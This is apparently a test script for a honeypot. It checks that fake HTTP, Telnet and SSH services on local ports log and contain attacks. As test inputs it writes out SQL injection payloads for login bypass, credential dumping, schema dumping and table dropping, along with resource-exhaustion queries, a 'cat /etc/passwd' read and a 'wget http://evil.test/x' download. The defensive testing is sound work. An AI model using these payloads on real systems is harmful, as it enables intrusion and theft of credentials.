"""End-to-end check on spare ports with a temporary log: python test_honeypot.py"""
import json
import os
import socket
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request

import paramiko

import honeypot
import report


def free_port():
    with socket.create_server(("127.0.0.1", 0)) as s:
        return s.getsockname()[1]


def read_until(recv, marker):
    data = b""
    while marker not in data:
        chunk = recv(1024)
        assert chunk, f"closed before {marker!r}, got {data!r}"
        data += chunk
    return data


def events(service, event):
    with open(honeypot.LOG_FILE) as f:
        return [e for e in json.load(f) if e["service"] == service and e["event"] == event]


def wait_for(service, event, count=1):
    for _ in range(100):
        found = events(service, event)
        if len(found) >= count:
            return found
        time.sleep(0.1)
    raise AssertionError(f"no {service} {event} logged")


def check_web():
    base = f"http://127.0.0.1:{honeypot.HTTP_PORT}"
    assert b'type="password"' in urllib.request.urlopen(base + "/login").read()
    form = urllib.parse.urlencode({"username": "admin", "password": "p&ss=1"}).encode()
    try:
        urllib.request.urlopen(base + "/login", form)
        raise AssertionError("login must never succeed")
    except urllib.error.HTTPError as exc:
        assert exc.code == 401
    login = events("http", "login_attempt")[0]
    assert (login["username"], login["password"]) == ("admin", "p&ss=1")

    check_sql_injection(base)

    form = urllib.parse.urlencode({"name": "Eve", "email": "e@x.test", "message": "hi"}).encode()
    assert b"Thank you" in urllib.request.urlopen(base + "/contact", form).read()
    assert events("http", "form_submission")[0]["fields"]["message"] == "hi"

    with socket.create_connection(("127.0.0.1", honeypot.HTTP_PORT)) as s:
        s.sendall(b"BREW /pot HTTP/1.1\r\n\r\n")
        s.recv(1024)
    assert "BREW" in wait_for("http", "bad_request")[0]["payload_text"]


def login(base, username, password):
    form = urllib.parse.urlencode({"username": username, "password": password}).encode()
    try:
        return urllib.request.urlopen(base + "/login", form).read().decode()
    except urllib.error.HTTPError as exc:
        return exc.read().decode()


def search(base, query):
    url = base + "/staff?" + urllib.parse.urlencode({"q": query})
    return urllib.request.urlopen(url).read().decode()


def check_sql_injection(base):
    assert "Welcome back, Daniel Hart" in login(base, "admin' --", "x")
    assert "Database error" in login(base, "'", "x")
    assert "Incorrect" in login(base, "admin' AND '1'='2' --", "x")
    stolen = search(base, "zzz' UNION SELECT username, password, role, email FROM users --")
    assert "Kb#Winter2024" in stolen and "Ahmad" not in stolen
    assert "CREATE TABLE users" in search(base, "zzz' UNION SELECT name, sql, 1, 1 FROM sqlite_master --")
    assert "Welcome back, Sarah Okafor" in login(base, "s.okafor", "Okafor!1987")
    # Nothing outside reads gets through, and nothing can exhaust memory or CPU.
    assert "not authorized" in search(base, "' UNION SELECT 1,2,3,4 FROM pragma_table_info('users') --")
    assert "too big" in search(base, "' UNION SELECT randomblob(500000000),1,1,1 --")
    assert "interrupted" in search(base, "' UNION SELECT a.name, b.name, c.name, d.name FROM staff a, staff b, staff c, "
                                         "staff d, users e, users f, users g, users h --")
    assert "Database error" in search(base, "'; DROP TABLE staff; --")
    assert "Ahmad Rahman" in search(base, "")

    logins = {e["username"]: e for e in events("http", "login_attempt")}
    assert logins["admin' --"]["sqli_suspected"] and logins["admin' --"]["accepted"]
    assert "INJECTION WORKED" in logins["admin' --"]["sql_result"]
    assert logins["s.okafor"]["honeytoken_used"] and not logins["s.okafor"]["sqli_suspected"]
    assert not logins["admin"]["sqli_suspected"]
    assert not events("http", "staff_search")[-1]["sqli_suspected"]


def check_report():
    text = report.build_report(json.load(open(honeypot.LOG_FILE)), {})
    assert "ATTACKER 1: 127.0.0.1" in text and "private or local address" in text
    assert "INJECTION WORKED" in text and "'root' / '123456' -> got in" in text
    assert "used a honeytoken password" in text and "'wget http://evil.test/x'" in text
    assert report.is_public("8.8.8.8") and not report.is_public("192.168.1.5")


def check_telnet():
    with socket.create_connection(("127.0.0.1", honeypot.TELNET_PORT), timeout=10) as s:
        read_until(s.recv, b"login: ")
        # Negotiation noise and a corrected typo must not end up in the username.
        s.sendall(b"\xff\xfd\x01\xff\xfa\x18\x00xterm\xff\xf0rooz\x7ft\r\n")
        read_until(s.recv, b"Password: ")
        s.sendall(b"first\r\n")
        read_until(s.recv, b"login: ")
        s.sendall(b"root\r\x00")
        read_until(s.recv, b"Password: ")
        s.sendall(b"second\r\n")
        read_until(s.recv, b"$ ")
        s.sendall(b"cat /etc/passwd\r\n")
        read_until(s.recv, b"command not found")
        s.sendall(b"unfinished")
    logins = events("telnet", "login_attempt")
    assert [(e["username"], e["password"], e["accepted"]) for e in logins] == [
        ("root", "first", False), ("root", "second", True)]
    raw = wait_for("telnet", "disconnect")[0]["payload_hex"]
    assert raw.startswith("fffd01")
    assert [e["command"] for e in events("telnet", "command")] == ["cat /etc/passwd", "unfinished"]


def ssh_login():
    transport = paramiko.Transport(("127.0.0.1", honeypot.SSH_PORT))
    transport.start_client(timeout=10)
    try:
        transport.auth_password("root", "toor")
        raise AssertionError("first password must be refused")
    except paramiko.AuthenticationException:
        pass
    transport.auth_password("root", "123456")
    return transport


def check_ssh():
    transport = ssh_login()
    channel = transport.open_session()
    channel.settimeout(10)
    channel.get_pty()
    channel.invoke_shell()
    read_until(channel.recv, b"$ ")
    channel.sendall(b"wget http://evil.test/x\r")
    read_until(channel.recv, b"command not found")
    channel.sendall(b"exit\r")
    assert channel.recv_exit_status() == 0
    transport.close()

    transport = ssh_login()
    channel = transport.open_session()
    channel.exec_command("uname -a")
    assert channel.recv_exit_status() == 127
    transport.close()

    logins = events("ssh", "login_attempt")
    assert [(e["password"], e["accepted"]) for e in logins] == [
        ("toor", False), ("123456", True)] * 2
    assert [e["command"] for e in events("ssh", "command")] == [
        "wget http://evil.test/x", "exit", "uname -a"]
    wait_for("ssh", "disconnect", 2)

    with socket.create_connection(("127.0.0.1", honeypot.SSH_PORT)) as s:
        s.sendall(b"hello, not ssh\n")
        s.shutdown(socket.SHUT_WR)
        assert s.recv(100).startswith(b"SSH-2.0-OpenSSH")
    assert wait_for("ssh", "disconnect", 3)[2]["payload_text"] == "hello, not ssh\n"


def check_log_safety():
    with open(honeypot.LOG_FILE, "w") as f:
        f.write("{broken")
    honeypot.record("test", "event", ("127.0.0.1", 1), "after corruption")
    assert len(events("test", "event")) == 1
    assert any(".corrupt-" in name for name in os.listdir("."))


if __name__ == "__main__":
    with tempfile.TemporaryDirectory() as folder:
        os.chdir(folder)
        honeypot.HTTP_PORT, honeypot.SSH_PORT, honeypot.TELNET_PORT = (free_port() for _ in range(3))
        honeypot.start()
        for check in (check_web, check_telnet, check_ssh, check_report, check_log_safety):
            check()
            print(f"ok {check.__name__}")
        os.chdir("/")
